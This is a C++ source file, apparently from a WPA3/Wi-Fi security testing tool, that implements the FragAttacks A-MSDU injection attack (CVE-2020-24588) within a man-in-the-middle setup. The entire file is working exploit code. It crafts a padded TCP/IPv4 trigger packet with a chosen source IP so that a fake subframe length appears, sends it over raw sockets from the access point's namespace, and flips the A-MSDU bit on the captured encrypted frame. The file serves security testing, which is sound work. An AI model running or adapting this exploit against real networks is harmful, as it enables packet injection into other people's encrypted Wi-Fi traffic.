#include "attacks/mc_mitm/amsdu/amsdu_24588.h"
#include <cerrno>
#include <cstring>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>
#include <stdexcept>
#include <string>
#include <string_view>
#include <sys/socket.h>
#include <system_error>
#include <thread>
#include <unistd.h>
#include "logger/log.h"
#include "net_parser/dot11/ccmp_defs.h"
#include "net_parser/dot11/common.h"
#include "net_parser/dot11/data.h"
#include "net_parser/dot11/mgmt.h"
#include "net_parser/ipv4_defs.h"
#include "net_parser/llc_snap_defs.h"
#include "net_parser/radiotap_defs.h"
#include "net_parser/tcp_defs.h"

namespace wpa3_tester::amsdu {
using namespace std;
constexpr uint16_t TRIGGER_IP_ID = 34; // A-MSDU subframe-1 length field = IP.id
constexpr uint16_t TRIGGER_SRC_PORT = 12345;
constexpr uint16_t TRIGGER_DST_PORT = 80;
constexpr uint8_t TRIGGER_PADDING_BYTE = 'A';
// FragAttacks amsdu-inject-bad
// Linux 5.10 strip the valid LLC/SNAP header from the start of a flipped A-MSDU
constexpr string_view TRIGGER_SOURCE_IP = "3.5.1.1";
// The source IP 3.5.1.1 makes the bogus first subframe length field 0x0305 (=773)
// 748 TCP padding bytes make IPv4+TCP+padding exactly 788 bytes -> real subframe starts at offset 788
constexpr size_t TRIGGER_TCP_PADDING_SIZE = 748;
constexpr size_t TRIGGER_PADDING_SIZE = sizeof(ipv4::Header) + sizeof(tcp::Header) + TRIGGER_TCP_PADDING_SIZE;
constexpr int SOCKET_OPTION_ENABLED = 1;

void AmsduAttack24588::prepare() {
	if(!victim_ip.empty()) { trigger_inner_size_ = compute_trigger_inner_size(); }
}

void AmsduAttack24588::perform_attack_hook() { send_trigger_24588(); }

bool AmsduAttack24588::should_schedule_dns_probe() const { return !victim_ip.empty(); }

void AmsduAttack24588::handle_rx_real_chan(const frame_raw_t &raw) {
	process_pending_hooks();
	if(is_trigger_frame(raw)) {
		const bool first = !cve24588_flipped_;
		log(LogLevel::INFO,
			"A-MSDU CVE-2020-24588: trigger frame{} (inner={}B), flipping A-MSDU bit",
			first ? "" : " retry",
			trigger_inner_size_);
		frame_raw_t modified = raw;
		flip_amsdu_bit(modified);
		// each trigger packet is a separate encrypted frame from the real AP
		// flip and transmit all of them
		// (because the single monitor-injected frame has no MAC retransmission)
		send_to_rogue(modified);
		cve24588_flipped_ = true;
		return;
	}
	AmsduAttack::handle_rx_real_chan(raw);
}

void AmsduAttack24588::send_trigger_24588() {
	if(victim_ip.empty() || cve24588_flipped_) { return; }
	log(LogLevel::INFO, "A-MSDU CVE-2020-24588: sending {} trigger packets to {}", trigger_count, victim_ip);
	const auto sf2 = build_ra_subframe(ap.get(SK::mac));
	ipv4::Address dst_addr{};
	try {
		dst_addr = ipv4::parse_address(victim_ip);
	} catch(const std::invalid_argument &) {
		log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: invalid victim_ip '{}'", victim_ip);
		return;
	}
	sockaddr_in dst{};
	dst.sin_family = AF_INET;
	memcpy(&dst.sin_addr, dst_addr.data(), dst_addr.size());
	// trigger must originate on the AP's side of the link
	// otherwise it never traverses the real AP (root netns has no route to the client subnet).
	const ipv4::Address src_addr = ipv4::parse_address(TRIGGER_SOURCE_IP);
	constexpr tcp::SegmentFields tcp_fields{
		.src_port = TRIGGER_SRC_PORT,
		.dst_port = TRIGGER_DST_PORT,
		.flags = tcp::FLAG_SYN,
		.window = tcp::WINDOW_MAX,
	};
	vector<uint8_t> tcp_payload;
	tcp_payload.reserve(TRIGGER_TCP_PADDING_SIZE + sf2.size());
	tcp_payload.insert(tcp_payload.end(), TRIGGER_TCP_PADDING_SIZE, TRIGGER_PADDING_BYTE);
	tcp_payload.insert(tcp_payload.end(), sf2.begin(), sf2.end());
	const auto tcp_segment = tcp::make_segment(src_addr, dst_addr, tcp_fields, tcp_payload);
	const auto pkt = ipv4::make_packet(src_addr, dst_addr, ipv4::PROTO_TCP, TRIGGER_IP_ID, tcp_segment);
	// send from inside the AP's network namespace
	// -> packet is route through the real AP and encrypted towards the victim
	const std::string ap_netns = ap[SK::netns].value_or("");
	const string netns_label = ap_netns.empty() ? "root" : ap_netns;
	int nfd = -1;
	if(!ap_netns.empty()) {
		nfd = open(("/var/run/netns/" + ap_netns).c_str(), O_RDONLY | O_CLOEXEC);
		if(nfd < 0) {
			log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: cannot open netns '{}': {}", ap_netns, strerror(errno));
			return;
		}
	}
	try {
		std::jthread worker([&]() {
			if(nfd >= 0 && setns(nfd, CLONE_NEWNET) != 0) {
				log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: setns '{}' failed: {}", ap_netns, strerror(errno));
				return;
			}
			const int fd = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
			if(fd < 0) {
				log(LogLevel::ERROR,
					"A-MSDU CVE-2020-24588: socket failed in netns '{}': {}",
					netns_label,
					strerror(errno));
				return;
			}
			constexpr int on = SOCKET_OPTION_ENABLED;
			if(setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &on, sizeof(on)) != 0) {
				log(LogLevel::ERROR,
					"A-MSDU CVE-2020-24588: setsockopt IP_HDRINCL failed in netns '{}': {}",
					netns_label,
					strerror(errno));
				close(fd);
				return;
			}
			if(setsockopt(fd, IPPROTO_IP, IP_FREEBIND, &on, sizeof(on)) != 0) {
				log(LogLevel::ERROR,
					"A-MSDU CVE-2020-24588: setsockopt IP_FREEBIND failed in netns '{}': {}",
					netns_label,
					strerror(errno));
				close(fd);
				return;
			}
			int sent = 0;
			for(int i = 0; i < trigger_count; ++i) {
				if(sendto(fd, pkt.data(), pkt.size(), 0, reinterpret_cast<const sockaddr *>(&dst), sizeof(dst)) >= 0) {
					sent++;
				} else {
					log(LogLevel::ERROR,
						"A-MSDU CVE-2020-24588: sendto {}/{} failed in netns '{}': {}",
						i + 1,
						trigger_count,
						netns_label,
						strerror(errno));
				}
			}
			close(fd);
			if(sent != trigger_count) {
				log(LogLevel::ERROR,
					"A-MSDU CVE-2020-24588: sent only {}/{} trigger packets in netns '{}'",
					sent,
					trigger_count,
					netns_label);
			} else {
				log(LogLevel::INFO,
					"A-MSDU CVE-2020-24588: sent {} trigger packets src={} netns={}",
					trigger_count,
					string(TRIGGER_SOURCE_IP),
					netns_label);
			}
		});
	} catch(const std::system_error &e) {
		if(nfd >= 0) { close(nfd); }
		log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: cannot start trigger thread: {}", e.what());
		return;
	}
	if(nfd >= 0) { close(nfd); }
}

// CVE-2020-24588 - detect trigger frame, flip A-MSDU bit
bool AmsduAttack24588::is_trigger_frame(const frame_raw_t &raw) const {
	if(trigger_inner_size_ == 0) { return false; }
	if(client_state.get_state() < ClientState::GotMitm) { return false; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(!rt_len) { return false; }
	if(raw.size() < rt_len + dot11::QOS_DATA_HDR_SIZE) { return false; }
	const size_t inner = raw.size() - rt_len;
	if(inner != trigger_inner_size_ && inner != trigger_inner_size_ + dot11::FCS_SIZE) { return false; }
	const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(hdr->type() != dot11::TYPE_DATA) { return false; }
	if(hdr->subtype() != dot11::QOS_DATA) { return false; }
	if(!hdr->is_set(dot11::FC1_FROM_DS)) { return false; }
	if(hdr->is_set(dot11::FC1_TO_DS)) { return false; }
	return true;
}

void AmsduAttack24588::flip_amsdu_bit(frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(!rt_len) { return; }
	const size_t qos_off = rt_len + sizeof(dot11::MgmtHdr);
	if(raw.size() <= qos_off) { return; }
	raw[qos_off] |= dot11::QOS_AMSDU_PRESENT;
}

size_t AmsduAttack24588::compute_trigger_inner_size() const {
	const auto sf2 = build_ra_subframe(ap.get(SK::mac));
	// inner = MAC_hdr(24)+QoS(2)+CCMP_hdr(8)+LLC/SNAP(8)+IPv4+TCP+TCP padding[TRIGGER_PADDING_SIZE=788]+sf2+CCMP_MIC(8)
	return dot11::QOS_DATA_HDR_SIZE + sizeof(dot11::CcmpHeader) + sizeof(llc_snap::Header) + TRIGGER_PADDING_SIZE +
		sf2.size() + sizeof(dot11::CcmpMic);
}
}
